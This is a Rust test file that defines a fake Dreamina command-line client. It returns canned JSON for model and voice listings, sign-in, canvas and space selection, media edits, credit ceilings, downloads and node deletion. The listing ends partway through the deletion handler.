use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use async_trait::async_trait;
use serde_json::{Value, json};
use tokio::sync::watch;
use tokio_util::sync::CancellationToken;

use super::dreamina::{
    AutoUpdate, CliReply, Counts, DREAMINA_LANE, Dreamina, DreaminaCli, DreaminaRequest, EDIT_CUTOUT, EDIT_DEPTH, EDIT_INTERPOLATE, EDIT_PROMOTE,
    EDIT_TRANSLATE, EDIT_UPSCALE, EDIT_VIDEO_EDIT, EXIT_LOGIN_REQUIRED, JOB_ID_OPTION, LOWEST_CLI_VERSION, MAX_ERROR_CHARS, MEDIA_ALREADY_SUBMITTED,
    MEDIA_PRICE_DEFERRED, MEDIA_PRICE_TIMEOUT, MEDIA_TIMEOUT, RESUME_OPTION, SubmissionHook, UPDATE_COMMANDS, edit_offers, format_install_error, mode_for,
    operation_progress, option_flags, project, read_result_bounded, read_submissions, register_submitted_hook,
};
use super::edits::{RECOVERY_AREA_UNBLENDED_WARNING, RECOVERY_EXPAND_UNBLENDED_WARNING};
use super::jobs::{GeneratedMedia, GenerationRequest, JobEvent, MediaClip, MediaFailure, MediaGenerator, MediaJobs, PriceRequest, ResolvedMedia};
use super::references::{ImageReference, Reference, References, Target};
use super::store::{Marks, MediaStore};
use crate::tidy::process::DEFAULT_PROCESS_TIMEOUT;

fn ok(data: Value) -> CliReply {
    CliReply { exit: 0, timed_out: false, body: json!({ "schemaVersion": "2", "ok": true, "data": data }), output: String::new() }
}

/// Rows shaped as `model list` prints them (CLI 1.4.0).
fn image_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": true, "values": ["1:1", "16:9", "9:16"] },
        { "flag": "--resolution", "required": true, "values": ["2K", "4K"] },
        { "flag": "--count", "required": false, "min": 1, "max": 8 }
    ]);
    json!({
        "type": "image", "model": "seedream_4.5", "displayName": "Seedream 4.5",
        "modes": [
            { "name": "i2i", "flags": flags, "references": { "min": 1, "max": 6, "types": [{ "mediaType": "image", "min": 1, "max": 6 }] }, "vipResolutions": ["4K"] },
            { "name": "t2i", "flags": flags, "references": { "min": 0, "max": 0, "types": [] }, "vipResolutions": ["4K"] }
        ]
    })
}

/// A model whose shape and quality are its own to choose unless the user picks one (GPT Image 2.5 on Dreamina).
fn optional_settings_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": false, "values": ["1:1", "16:9"] },
        { "flag": "--resolution", "required": true, "values": ["1K", "2K"] },
        { "flag": "--quality", "required": false, "values": ["low", "medium", "high"] }
    ]);
    json!({
        "type": "image", "model": "gpt_image_flare", "displayName": "GPT Image Flare",
        "modes": [{ "name": "t2i", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

fn video_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": true, "values": ["16:9", "9:16"] },
        { "flag": "--resolution", "required": true, "values": ["480p", "720p"] },
        { "flag": "--duration", "required": true, "min": 4, "max": 15, "step": 1 }
    ]);
    json!({
        "type": "video", "model": "seedance_2.5", "displayName": "Dreamina Seedance 2.5",
        "modes": [
            { "name": "first_last_frame", "flags": flags, "references": { "min": 2, "max": 2, "types": [{ "mediaType": "image", "min": 2, "max": 2 }] } },
            { "name": "first_last_frame", "flags": flags, "references": { "min": 1, "max": 1, "types": [{ "mediaType": "image", "min": 1, "max": 1 }] } },
            { "name": "m2v", "flags": flags, "references": { "min": 1, "max": 12, "types": [
                { "mediaType": "image", "min": 0, "max": 9 }, { "mediaType": "video", "min": 0, "max": 3 }, { "mediaType": "audio", "min": 0, "max": 3 }
            ] }, "forbiddenParamCombinations": { "resolution": { "data_type": "string", "string_value": "720p" } } },
            { "name": "t2v", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }
        ]
    })
}

fn listed_lengths_row() -> Value {
    json!({
        "type": "video", "model": "ltx_2.5_pro", "displayName": "LTX 2.5 Pro",
        "modes": [{ "name": "t2v", "flags": [{ "flag": "--duration", "required": true, "values": ["6", "8", "10"] }], "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// A model that renders drafts, as `model list` prints it.
fn draft_row() -> Value {
    json!({
        "type": "video", "model": "seedance_2.5_draft", "displayName": "Seedance 2.5 Draft",
        "modes": [{ "name": "t2v", "flags": [
            { "flag": "--prompt", "required": true }, { "flag": "--duration", "required": true, "min": 4, "max": 30 }
        ], "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// A speech model whose voice comes from its references or its words, or is read from its voice list.
fn speech_row() -> Value {
    json!({
        "type": "audio", "model": "seed_audio_v1", "displayName": "Seed Audio",
        "modes": [
            { "name": "tts", "scenario": "omni-dubbing", "flags": [
                { "flag": "--scenario", "required": true, "values": ["omni-dubbing"] }, { "flag": "--prompt", "required": true }
            ], "references": { "min": 0, "max": 3, "types": [{ "mediaType": "image", "min": 0, "max": 1 }, { "mediaType": "audio", "min": 0, "max": 3 }],
                "mutuallyExclusiveTypes": ["image", "audio"] } },
            { "name": "tts", "scenario": "text-reading", "flags": [
                { "flag": "--scenario", "required": true, "values": ["text-reading"] }, { "flag": "--voice-name", "required": true }, { "flag": "--prompt", "required": true }
            ], "references": { "min": 0, "max": 1, "types": [{ "mediaType": "audio", "min": 0, "max": 1 }] } }
        ]
    })
}

/// A plain speech model, as `model list` prints it: its words alone, read in a voice from its list.
fn plain_speech_row() -> Value {
    json!({
        "type": "audio", "model": "legacy_tts", "displayName": "Seed TTS",
        "modes": [{ "name": "tts", "flags": [{ "flag": "--prompt", "required": true }], "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// Seed Audio as `model ls` prints it from CLI 1.5: a voice is named by a required `--voice-id`, and
/// `--voice-name` is gone.
fn speech_row_1_5() -> Value {
    json!({
        "type": "audio", "model": "seed_audio_v1", "displayName": "Seed Audio 1.0",
        "modes": [
            { "scenario": "omni-dubbing", "name": "tts", "flags": [
                { "flag": "--scenario", "required": true, "values": ["omni-dubbing"] }, { "flag": "--voice-id", "required": false },
                { "flag": "--prompt", "required": true, "minLength": 1, "maxLength": 3000 }
            ], "references": { "min": 0, "max": 3, "types": [{ "mediaType": "image", "min": 0, "max": 1 }, { "mediaType": "audio", "min": 0, "max": 3 }],
                "mutuallyExclusiveTypes": ["image", "audio"] } },
            { "scenario": "text-reading", "name": "tts", "flags": [
                { "flag": "--scenario", "required": true, "values": ["text-reading"] }, { "flag": "--voice-id", "required": true },
                { "flag": "--prompt", "required": true, "minLength": 1, "maxLength": 3000 }
            ], "references": { "min": 0, "max": 1, "types": [{ "mediaType": "audio", "min": 0, "max": 1 }] } }
        ]
    })
}

/// Seed Audio 1.5 as `model ls` prints it (CLI 1.5.2): its dubbing keeps a picture apart from audio and from video
/// by `mutuallyExclusiveTypeGroups` alone.
fn grouped_speech_row() -> Value {
    json!({
        "type": "audio", "model": "seed_audio_v1_5", "displayName": "Seed Audio 1.5",
        "modes": [
            { "scenario": "omni-dubbing", "name": "tts", "flags": [
                { "flag": "--scenario", "required": true, "values": ["omni-dubbing"] }, { "flag": "--voice-id", "required": false },
                { "flag": "--prompt", "required": true, "minLength": 1, "maxLength": 10000 }
            ], "references": { "min": 0, "max": 7, "types": [
                { "mediaType": "image", "min": 0, "max": 1 }, { "mediaType": "audio", "min": 0, "max": 6 }, { "mediaType": "video", "min": 0, "max": 1 }
            ], "mutuallyExclusiveTypeGroups": [["image", "audio"], ["image", "video"]] } },
            { "scenario": "text-reading", "name": "tts", "flags": [
                { "flag": "--scenario", "required": true, "values": ["text-reading"] }, { "flag": "--voice-id", "required": true },
                { "flag": "--prompt", "required": true, "minLength": 1, "maxLength": 300 }
            ], "references": { "min": 0, "max": 0, "types": [] } }
        ]
    })
}

/// Seed TTS as `model ls` prints it from CLI 1.5: its voice is a required `--voice-id`.
fn plain_speech_row_1_5() -> Value {
    json!({
        "type": "audio", "model": "legacy_tts", "displayName": "Seed TTS",
        "modes": [{ "name": "tts", "flags": [{ "flag": "--voice-id", "required": true }, { "flag": "--prompt", "required": true }],
            "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// A model that makes its own background, as `model ls` prints Seedream 5.5 from CLI 1.5.2.
fn background_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": true, "values": ["1:1", "16:9"] },
        { "flag": "--resolution", "required": true, "values": ["2K", "4K"] },
        { "flag": "--background", "required": false, "values": ["auto", "opaque", "transparent"], "defaultValue": "auto" }
    ]);
    json!({
        "type": "image", "model": "seedream_5.5", "displayName": "Seedream 5.5",
        "modes": [
            { "name": "i2i", "flags": flags, "references": { "min": 1, "max": 6, "types": [{ "mediaType": "image", "min": 1, "max": 6 }] } },
            { "name": "t2i", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }
        ]
    })
}

/// The parts of `schema` Mixdog reads, as CLI 1.4.0 and 1.5.2 print them (the rework flags are identical in
/// both): the model and voice lists by their word, and each rework's settings.
fn schema_tree(newer: bool) -> Value {
    let listing = if newer { "ls" } else { "list" };
    let node_ids = json!({ "name": "node-id", "type": "string[]", "required": true, "constraints": "1..20 unique canonical source Node IDs; successful consumable media required" });
    let ceiling = json!({ "name": "credit-ceiling", "type": "integer", "required": false, "default": "0", "constraints": ">=0; approval only when explicitly supplied; entire batch ceiling" });
    let rework = |name: &str, kind: &str, settings: Value| {
        let mut flags = vec![node_ids.clone(), ceiling.clone()];
        flags.extend(settings.as_array().cloned().unwrap_or_default());
        json!({ "name": name, "subcommands": [{ "name": kind, "flags": flags }] })
    };
    // CLI 1.5.2 also edits a video by a prompt and translates one, each on one source.
    let one_video = |constraints: &str| json!({ "name": "node-id", "type": "string[]", "required": true, "constraints": constraints });
    let added = json!([
        { "name": "video-edit", "flags": [one_video("One canonical source video Node ID"), ceiling,
            { "name": "prompt", "type": "string", "required": true, "constraints": "Editing instructions with optional {{node:ID}} or {{res:ID}} references" },
            { "name": "ref", "type": "string[]", "required": false, "constraints": "Ordered node:ID or res:ID references" }] },
        { "name": "translate", "subcommands": [{ "name": "video", "flags": [one_video("exactly one ready source video node, up to 6 minutes"), ceiling,
            { "name": "target-language", "type": "string[]", "required": true,
                "constraints": "1..20 unique non-blank BCP-47 language codes; run node translate video inspect to list supported languages in the current region" }],
            "subcommands": [{ "name": "inspect", "flags": [one_video("exactly one canonical source video Node ID")] }] }] }
    ]);
    let mut tree = schema_body(listing, &node_ids, &ceiling, rework);
    if newer {
        tree["subcommands"][2]["subcommands"].as_array_mut().unwrap().extend(added.as_array().unwrap().iter().cloned());
    }
    tree
}

fn schema_body(listing: &str, node_ids: &Value, ceiling: &Value, rework: impl Fn(&str, &str, Value) -> Value) -> Value {
    json!({ "schemaVersion": "2", "subcommands": [
        { "name": "model", "subcommands": [{ "name": listing, "flags": [{ "name": "type", "type": "string" }] }] },
        { "name": "voice", "subcommands": [{ "name": listing, "flags": [{ "name": "model" }, { "name": "count" }, { "name": "offset" }] }] },
        { "name": "node", "subcommands": [
            { "name": "upscale", "subcommands": [
                { "name": "image", "flags": [node_ids.clone(), ceiling.clone(),
                    { "name": "mode", "type": "string", "required": false, "default": "pro", "description": "normal=upscale; pro=smart upscale", "constraints": "normal|pro" },
                    { "name": "resolution", "type": "string", "required": false, "constraints": "2K|4K|8K; required for pro and rejected for normal; target-vs-source eligibility remains server-authoritative" },
                    { "name": "model", "type": "string", "required": false, "constraints": "image_upscale_ model; pro only; requires resolution; mutually exclusive with detail; eligibility and price remain server-authoritative" },
                    { "name": "detail", "type": "integer", "required": false, "default": "50", "constraints": "1..100; base pro only; omit for normal or a named model" }
                ] },
                { "name": "video", "flags": [node_ids.clone(), ceiling.clone(),
                    { "name": "resolution", "type": "string", "required": true, "constraints": "2K|4K; server validates actual original dimensions and duration" },
                    { "name": "model", "type": "string", "required": false, "constraints": "optional canonical upscaling model from model <name> --kind post_edit --type video; omission preserves the default model" }
                ] }
            ] },
            rework("cutout", "image", json!([])),
            rework("interpolate", "video", json!([{ "name": "fps", "type": "integer", "required": true, "constraints": "30|60; server validates effective source FPS and entitlement" }])),
            rework("depth-capture", "video", json!([{ "name": "resolution", "type": "string", "required": false, "default": "480p", "constraints": "480p|720p; output short edge" }]))
        ] }
    ] })
}

/// `model upscale --kind post_edit --type <kind>` as the service answers it: the upscale models it names.
fn upscale_spec(kind: &str) -> Value {
    let (feature, names) =
        if kind == "image" { ("pro_hd", json!(["image_upscale_paz"])) } else { ("upscale", json!(["video_upscale_paz", "video_upscale_mediakit_fast"])) };
    json!({ "query": "upscale", "matches": [{ "kind": "post_edit", "resourceType": kind, "postEdit": { "feature": feature, "params": [
        { "name": "resolution", "dataType": "string", "presence": "required", "rule": { "kind": "enum", "stringValues": ["2K", "4K"] } },
        { "name": "model_name", "dataType": "string", "presence": "optional", "rule": { "kind": "enum", "stringValues": names } }
    ] } }] })
}

/// `voice list` pages of `model` as the service prints them: one voice a page, the tags in Chinese.
fn voice_page(model: &str, offset: &str) -> Value {
    let (voice, more) = match offset {
        "0" => {
            (json!({ "voiceName": "Good Guy", "voiceId": "1921", "tags": { "accent": "适合口播", "age": "青年", "gender": "男", "language": "英文" } }), true)
        }
        _ => (json!({ "voiceName": "Queen", "voiceId": "1922", "tags": { "gender": "女" } }), false),
    };
    let mut models = serde_json::Map::new();
    models.insert(model.to_owned(), json!({ "items": [voice], "hasMore": more, "nextOffset": 1 }));
    json!({ "models": models })
}

/// The CLI as the service answers it: every call is recorded, a download writes the result file, a
/// generation returns as many results as its `--count`.
struct FakeCli {
    calls: Mutex<Vec<Vec<String>>>,
    price: i64,
    result: Vec<u8>,
    vip: bool,
    /// The `meta.updateRecommendation` every reply carries.
    update: Option<Value>,
    /// The edition `version` reports.
    distribution: Mutex<Value>,
    installed: Mutex<Vec<(String, String)>>,
    /// The CLI's own sign-in: cleared by `auth logout`, made again by `auth wait`.
    signed_in: AtomicBool,
    /// Models a stale credential store: `auth status` still reports `loggedIn: true`, while
    /// server-validated calls (`auth account`, `model list`, `voice list`) exit 11 (`EXIT_LOGIN_REQUIRED`).
    session_expired: AtomicBool,
    /// Every cutout is refused, as for a picture without a subject.
    refuse_cutout: AtomicBool,
    /// Every node save is refused, as for a reference the canvas no longer holds.
    refuse_saves: AtomicBool,
    /// Answers as CLI 1.5.2 does (`model ls`, `voice ls`, `--voice-id` speech, a model with its own background);
    /// as CLI 1.4.0 while unset.
    newer: AtomicBool,
    /// The runs of a batch, by language or by place (`"1"` the second), that end failed.
    failing: Mutex<Vec<String>>,
    /// The runs of a batch, by language or by place, Dreamina holds no record of and says could be submitted again.
    unknown: Mutex<Vec<String>>,
    /// The runs of a batch, by language or by place, still running at every query.
    running: Mutex<Vec<String>>,
    /// The team space is the selected one (`space use team 123`).
    team: AtomicBool,
    /// The signed-in account's user id.
    user: AtomicU64,
    /// The canvas each account selects in each of its spaces (personal, team), as `canvas create --use` leaves it.
    selected: Mutex<HashMap<(u64, bool), String>>,
    /// The next canvas is made while the team space is selected outside Mixdog (`project-elsewhere`): `true` leaves
    /// it selected, `false` switches back at once.
    made_elsewhere: Mutex<Option<bool>>,
    /// The `teamSpaceDiscovery` `auth account` carries.
    discovery: Mutex<Option<Value>>,
    /// Deletions go through while this is open; a test closes it to see what happens before a node is taken off.
    deletions: watch::Sender<bool>,
    /// The nodes taken off the canvas, in order.
    deleted: watch::Sender<Vec<String>>,
}

impl FakeCli {
    fn new(price: i64) -> Arc<Self> {
        Arc::new(Self::with(price, true, None))
    }

    fn with(price: i64, vip: bool, update: Option<Value>) -> Self {
        Self {
            calls: Mutex::default(),
            price,
            result: b"\x89PNG\r\n\x1a\nresult".to_vec(),
            vip,
            update,
            distribution: Mutex::new(json!("global")),
            installed: Mutex::default(),
            signed_in: AtomicBool::new(true),
            session_expired: AtomicBool::new(false),
            refuse_cutout: AtomicBool::new(false),
            refuse_saves: AtomicBool::new(false),
            newer: AtomicBool::new(false),
            failing: Mutex::default(),
            unknown: Mutex::default(),
            running: Mutex::default(),
            team: AtomicBool::new(false),
            user: AtomicU64::new(1),
            selected: Mutex::default(),
            made_elsewhere: Mutex::default(),
            discovery: Mutex::default(),
            deletions: watch::channel(true).0,
            deleted: watch::channel(Vec::new()).0,
        }
    }

    fn calls(&self) -> Vec<Vec<String>> {
        self.calls.lock().unwrap().clone()
    }

    /// The first two words of every call (`node quote`, `resource download`, …).
    fn steps(&self) -> Vec<String> {
        self.calls().iter().map(|call| call.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect()
    }

    fn call_of(&self, step: &str) -> Vec<String> {
        self.calls().into_iter().find(|call| call.iter().take(2).cloned().collect::<Vec<_>>().join(" ") == step).unwrap_or_default()
    }

    fn last_of(&self, step: &str) -> Vec<String> {
        self.calls().into_iter().rev().find(|call| call.iter().take(2).cloned().collect::<Vec<_>>().join(" ") == step).unwrap_or_default()
    }
}

fn value_of<'a>(args: &'a [String], name: &str) -> &'a str {
    args.iter().find_map(|arg| arg.strip_prefix(&format!("{name}="))).unwrap_or_default()
}

/// Every value a repeated flag takes, in order.
fn values_of(args: &[String], name: &str) -> Vec<String> {
    args.iter().filter_map(|arg| arg.strip_prefix(&format!("{name}="))).map(str::to_owned).collect()
}

/// Where `submit` stands in the batch that submitted it (several sources, or a translation), and what that run works
/// on: its language, else its source node.
fn batch_run(calls: &[Vec<String>], submit: &str) -> Option<(usize, String)> {
    calls.iter().find_map(|call| {
        let submits = values_of(call, "--submit-id");
        let languages = values_of(call, "--target-language");
        let position = submits.iter().position(|id| id == submit)?;
        (submits.len() > 1 || !languages.is_empty())
            .then(|| (position, if languages.is_empty() { values_of(call, "--node-id")[position].clone() } else { languages[position].clone() }))
    })
}

#[async_trait]
impl DreaminaCli for FakeCli {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.installed.lock().unwrap().push((terminal.to_owned(), command.to_owned()));
        Ok(())
    }

    async fn run(&self, args: Vec<String>, _timeout: Duration, _cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["node".to_owned(), "delete".to_owned()]) {
            let _ = self.deletions.subscribe().wait_for(|open| *open).await;
        }
        let mut reply = self.answer(&args);
        if let Some(update) = &self.update {
            reply.body["meta"] = json!({ "updateRecommendation": update });
        }
        reply
    }
}

impl FakeCli {
    fn session_rejected(&self) -> bool {
        !self.signed_in.load(Ordering::SeqCst) || self.session_expired.load(Ordering::SeqCst)
    }

    fn login_required() -> CliReply {
        CliReply {
            exit: EXIT_LOGIN_REQUIRED,
            timed_out: false,
            body: json!({ "ok": false, "error": { "code": EXIT_LOGIN_REQUIRED, "message": "Login required." } }),
            output: String::new(),
        }
    }

    /// A post-edit submitted as the service answers it: one run per source, or per language of a translation, each
    /// charged the price; a batch of several whose total passes its ceiling is refused whole before anything runs.
    fn post_edit(&self, args: &[String]) -> CliReply {
        let (nodes, languages, submits) = (values_of(args, "--node-id"), values_of(args, "--target-language"), values_of(args, "--submit-id"));
        let runs: Vec<(String, String)> = if languages.is_empty() {
            nodes.iter().map(|node| (node.clone(), String::new())).collect()
        } else {
            languages.iter().map(|language| (nodes[0].clone(), language.clone())).collect()
        };
        let total = self.price * runs.len() as i64;
        if runs.len() > 1 && value_of(args, "--credit-ceiling").parse::<i64>().is_ok_and(|ceiling| total > ceiling) {
            return CliReply {
                exit: 10,
                timed_out: false,
                body: json!({ "schemaVersion": "2", "ok": false,
                    "error": { "code": 40018, "message": format!("The batch needs {total} credits exceeds the approved credit ceiling.") },
                    "creditConfirmation": { "reason": "over_ceiling", "minimumCreditCeiling": total } }),
                output: String::new(),
            };
        }
        let single = runs.len() == 1 && languages.is_empty();
        let items: Vec<Value> = runs
            .iter()
            .enumerate()
            .map(|(index, (node, language))| {
                let output = if single { "node_output".to_owned() } else { format!("node_output_{index}") };
                let mut item = json!({ "sourceNodeId": node, "submitId": submits.get(index).cloned().unwrap_or_default(), "nodeId": output,
                    "resourceIds": [], "state": "submitted", "authorizedCredits": self.price });
                if !language.is_empty() {
                    item["targetLanguage"] = json!(language);
                }
                item
            })
            .collect();
        ok(json!({ "items": items, "totalMaxCredits": total }))
    }

    fn answer(&self, args: &[String]) -> CliReply {
        self.calls.lock().unwrap().push(args.to_vec());
        let words: Vec<&str> = args.iter().map(String::as_str).collect();
        let newer = self.newer.load(Ordering::SeqCst);
        let listing = if newer { "ls" } else { "list" };
        match words.as_slice() {
            ["schema"] => ok(schema_tree(newer)),
            ["model", "upscale", "--kind", "post_edit", "--type", kind] => ok(upscale_spec(kind)),
            ["model" | "voice", verb, ..] if (*verb == "ls" || *verb == "list") && *verb != listing => CliReply {
                exit: 2,
                timed_out: false,
                body: json!({ "schemaVersion": "2", "ok": false, "error": { "code": 2, "message": "The request parameters are invalid.", "diagnostics": [
                    { "detail": "The command contains an unrecognized subcommand." }
                ] } }),
                output: String::new(),
            },
            ["model", _, ..] if words[1] == listing && self.session_rejected() => Self::login_required(),
            ["model", "ls", "--type", "image"] if newer => ok(json!({ "items": [image_row(), background_row()] })),
            ["model", "ls", "--type", "audio"] if newer => ok(json!({ "items": [speech_row_1_5(), grouped_speech_row(), plain_speech_row_1_5()] })),
            ["model", _, "--type", "image"] if words[1] == listing => ok(json!({ "items": [image_row()] })),
            ["model", _, "--type", "video"] if words[1] == listing => ok(json!({ "items": [video_row(), draft_row()] })),
            ["model", _, "--type", "audio"] if words[1] == listing => ok(json!({ "items": [speech_row(), plain_speech_row()] })),
            ["voice", _, ..] if words[1] == listing && self.session_rejected() => Self::login_required(),
            ["voice", _, ..] if words[1] == listing => ok(voice_page(value_of(args, "--model"), value_of(args, "--offset"))),
            ["auth", "status", ..] => ok(json!({ "loggedIn": self.signed_in.load(Ordering::SeqCst) })),
            ["auth", "logout", ..] => {
                self.signed_in.store(false, Ordering::SeqCst);
                self.session_expired.store(false, Ordering::SeqCst);
                ok(json!({ "loggedOut": true }))
            }
            ["auth", "login", ..] if self.signed_in.load(Ordering::SeqCst) => ok(json!({ "status": "reused" })),
            ["auth", "login", ..] => ok(json!({ "status": "authorization_required", "challenge": {
                "deviceCode": "device-1", "userCode": "ABCD-1234", "verificationUri": "https://dreamina.example/device", "expiresAt": "2030-01-01T00:00:00Z"
            } })),
            ["auth", "wait", ..] => {
                self.signed_in.store(true, Ordering::SeqCst);
                self.session_expired.store(false, Ordering::SeqCst);
                ok(json!({ "status": "logged_in" }))
            }
            ["version", ..] => ok(json!({ "version": "1.4.0", "distribution": self.distribution.lock().unwrap().clone() })),
            ["auth", "account", ..] if self.session_rejected() => Self::login_required(),
            ["auth", "account", ..] => {
                let mut account =
                    json!({ "displayName": "jaeyoung", "userId": self.user.load(Ordering::SeqCst), "availableCredits": "59026", "isVip": self.vip });
                if let Some(discovery) = self.discovery.lock().unwrap().clone() {
                    account["teamSpaceDiscovery"] = discovery;
                }
                ok(account)
            }
            ["model", "seedance_2.5_draft"] => ok(json!({ "matches": [{ "kind": "generation", "generation": {
                "model": "seedance_2.5_draft", "generationKind": "sample",
                "draftPromotion": { "params": [{ "name": "resolution", "rule": { "kind": "enum", "stringValues": ["1080p", "4k"] } }] }
            } }] })),
            ["model", _] => ok(json!({ "matches": [] })),
            ["canvas", "create", ..] => {
                let elsewhere = self.made_elsewhere.lock().unwrap().take();
                let (project, team) = if elsewhere.is_some() { ("project-elsewhere", true) } else { ("project-1", self.team.load(Ordering::SeqCst)) };
                if args.iter().any(|arg| arg == "--use") {
                    self.selected.lock().unwrap().insert((self.user.load(Ordering::SeqCst), team), project.to_owned());
                }
                if elsewhere == Some(true) {
                    self.team.store(true, Ordering::SeqCst);
                }
                ok(json!({ "project": { "projectId": project, "webUrl": "https://dreamina.example/canvas" } }))
            }
            ["node", "create", ..] if self.refuse_saves.load(Ordering::SeqCst) => CliReply {
                exit: 1,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 1, "message": "A reference resource was not found." } }),
                output: String::new(),
            },
            // CLI 1.4.0 saves no image node without a title unless it runs at once.
            ["node", "create", "image", ..] if !args.iter().any(|arg| arg == "--run" || arg.starts_with("--title=")) => CliReply {
                exit: 2,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 2, "message": "The request parameters are invalid.", "diagnostics": [
                    { "detail": "title is required when creating an image node." }
                ] } }),
                output: String::new(),
            },
            ["node", "create", ..] => ok(json!({ "node": { "nodeId": value_of(args, "--node-id") } })),
            ["resource", "upload", ..] => ok(json!({ "resourceId": "upload-1", "mediaType": value_of(args, "--type") })),
            ["node", "cutout", ..] if self.refuse_cutout.load(Ordering::SeqCst) => ok(json!({
                "items": [{ "sourceNodeId": value_of(args, "--node-id"), "state": "failed", "error": { "message": "No subject was found." } }]
            })),
            ["node", "translate", "video", "inspect", ..] => ok(json!({ "items": [{
                "sourceNodeId": value_of(args, "--node-id"), "errorCode": 0,
                "preflight": { "status": "ready", "observedAtMs": 0, "requested": {}, "videoTranslation": {
                    "model": "video_translation", "maxSourceDurationMs": 360000, "maxLanguages": 20, "targetLanguages": ["en", "ja", "ko"]
                } }
            }] })),
            ["node", "upscale" | "cutout" | "interpolate" | "depth-capture", "image" | "video", ..]
            | ["node", "video-edit", ..]
            | ["node", "translate", "video", ..] => self.post_edit(args),
            ["node", "promote", "video-sample", ..] => {
                ok(json!({ "nodeId": "node_final", "resourceIds": [], "authorizedCredits": self.price, "totalMaxCredits": self.price }))
            }
            ["node", "quote", ..] => {
                ok(json!({ "items": [{ "nodeId": value_of(args, "--node-id"), "maxCredits": self.price }], "totalMaxCredits": self.price }))
            }
            ["node", "confirm", ..] => ok(json!({ "creditConfirmationToken": "token-1", "creditCeiling": self.price })),
            // Dreamina records each result one credit below the price it named.
            ["node", "show", ..] => {
                let resources: Vec<Value> = (1..=8)
                    .map(|n| json!({ "resourceId": format!("resource-{n}"), "type": "image", "status": "success", "creditsAmount": self.price - 1 }))
                    .collect();
                ok(json!({ "nodes": [{ "node": { "nodeId": value_of(args, "--node-id"), "resources": resources } }] }))
            }
            ["node", "run", ..] => {
                ok(json!({ "items": [{ "nodeId": value_of(args, "--node-id"), "submitId": value_of(args, "--submit-id"), "state": "submitted" }] }))
            }
            ["operation", "wait", submit, ..] if batch_run(&self.calls(), submit).is_some() => {
                let (position, run) = batch_run(&self.calls(), submit).unwrap_or_default();
                let named = |listed: &Mutex<Vec<String>>| listed.lock().unwrap().iter().any(|entry| *entry == run || *entry == position.to_string());
                if named(&self.unknown) {
                    return ok(json!({ "state": "unknown", "resources": [], "submission": { "state": "absent", "resubmittable": true } }));
                }
                if named(&self.running) {
                    return CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": { "state": "running" } }), output: String::new() };
                }
                if named(&self.failing) {
                    return ok(
                        json!({ "state": "failed", "resources": [{ "resourceId": format!("lost-{run}"), "state": "failed", "message": "No subject was found." }] }),
                    );
                }
                ok(json!({ "state": "succeeded", "resources": [{ "resourceId": format!("made-{run}"), "state": "succeeded" }] }))
            }
            ["operation", "wait", ..] => {
                let created = self.calls().into_iter().rev().find(|call| call.starts_with(&["node".to_owned(), "create".to_owned()])).unwrap_or_default();
                let count = value_of(&created, "--count").parse::<usize>().unwrap_or(1);
                let resources: Vec<Value> = (1..=count).map(|n| json!({ "resourceId": format!("resource-{n}"), "state": "succeeded" })).collect();
                ok(json!({ "state": "succeeded", "resources": resources }))
            }
            ["resource", "download", resource, ..] if args.iter().any(|arg| arg == "--attachment=subtitle") => {
                let folder = PathBuf::from(value_of(args, "--output"));
                std::fs::create_dir_all(&folder).unwrap();
                let path = folder.join("dub.srt");
                std::fs::write(&path, format!("1\n00:00:00,000 --> 00:00:02,000\n{resource}\n")).unwrap();
                ok(json!({ "resourceId": resource, "path": path.to_string_lossy(), "contentType": "application/x-subrip" }))
            }
            ["space", ..] if !newer => CliReply {
                exit: 2,
                timed_out: false,
                body: json!({ "schemaVersion": "2", "ok": false, "error": { "code": 2, "message": "The request parameters are invalid.", "diagnostics": [
                    { "detail": "The command contains an unrecognized subcommand." }
                ] } }),
                output: String::new(),
            },
            ["space", "current"] => {
                let (user, team) = (self.user.load(Ordering::SeqCst), self.team.load(Ordering::SeqCst));
                let mut current = if team {
                    json!({ "kind": "team", "userId": user.to_string(), "checkedAt": 0, "credits": { "available": "59026" },
                        "team": { "teamId": "123", "name": "Studio Team", "role": "member", "status": "active", "credits": { "scope": "team_member", "available": "800" } } })
                } else {
                    json!({ "kind": "personal", "userId": user.to_string(), "checkedAt": 0, "credits": { "available": "45194" } })
                };
                if let Some(project) = self.selected.lock().unwrap().get(&(user, team)) {
                    current["currentCanvas"] = json!({ "canvas": { "projectId": project }, "permissions": { "canRead": true, "canEdit": true } });
                }
                ok(current)
            }
            ["space", "use", "personal"] => {
                self.team.store(false, Ordering::SeqCst);
                ok(json!({ "kind": "personal", "userId": "1", "checkedAt": 0 }))
            }
            ["space", "use", "team", "123"] => {
                self.team.store(true, Ordering::SeqCst);
                ok(json!({ "kind": "team", "userId": "1", "checkedAt": 0 }))
            }
            ["resource", "download", resource, ..] => {
                let folder = PathBuf::from(value_of(args, "--output"));
                std::fs::create_dir_all(&folder).unwrap();
                let path = folder.join("result.png");
                let bytes = [self.result.as_slice(), resource.as_bytes()].concat();
                std::fs::write(&path, &bytes).unwrap();
                ok(json!({ "resourceId": resource, "path": path.to_string_lossy(), "size": bytes.len(), "contentType": "image/png" }))
            }
            ["node", "delete", "confirm", ..] => ok(json!({ "deleteConfirmationToken": "delete-1" })),
            ["node", "delete", ..] => {
                self.deleted.send_modify(|nodes| nodes.push(value_of(args, "--node-id").to_owned()));
